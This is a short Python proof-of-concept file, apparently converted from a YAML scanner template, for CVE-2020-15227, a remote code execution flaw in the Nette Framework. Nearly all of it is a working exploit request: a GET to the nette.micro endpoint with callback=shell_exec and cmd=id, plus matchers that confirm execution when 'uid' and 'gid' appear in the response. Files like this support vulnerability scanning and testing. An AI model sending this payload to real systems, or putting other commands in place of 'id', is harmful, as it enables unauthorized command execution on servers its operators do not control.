# -*- coding: utf-8 -*-
# POC: nette Framework  RCE  [severity: high]
# 源文件: 44 - T9.yaml  (由 poc2py.py 从 YAML 精确转换, 1:1 镜像)
# Python 脚本 POC: vuln5.py 加载器 exec 后提取模块级 POC 字典, 语义与 YAML 完全一致
# 5 要素: info(名称/等级) / http[].method|path(目标) / payloads(载荷) /
#          http[].matchers(状态码/返回信息) / extractors(指纹提取)
POC = {'id': 'CVE-2020-15227',
 'info': {'name': 'nette Framework  RCE',
          'author': 'hackergautam',
          'severity': 'high',
          'reference': 'unknown',
          'tags': 'cve,cve2020,nette,rce'},
 'requests': [{'method': 'GET',
               'path': ['{{BaseURL}}/index.php/nette.micro/?callback=shell_exec&cmd=id&what=-1'],
               'matchers-condition': 'and',
               'matchers': [{'type': 'word',
                             'words': ['uid', 'gid'],
                             'part': 'body',
                             'condition': 'and'},
                            {'type': 'status', 'status': [200]}]}]}
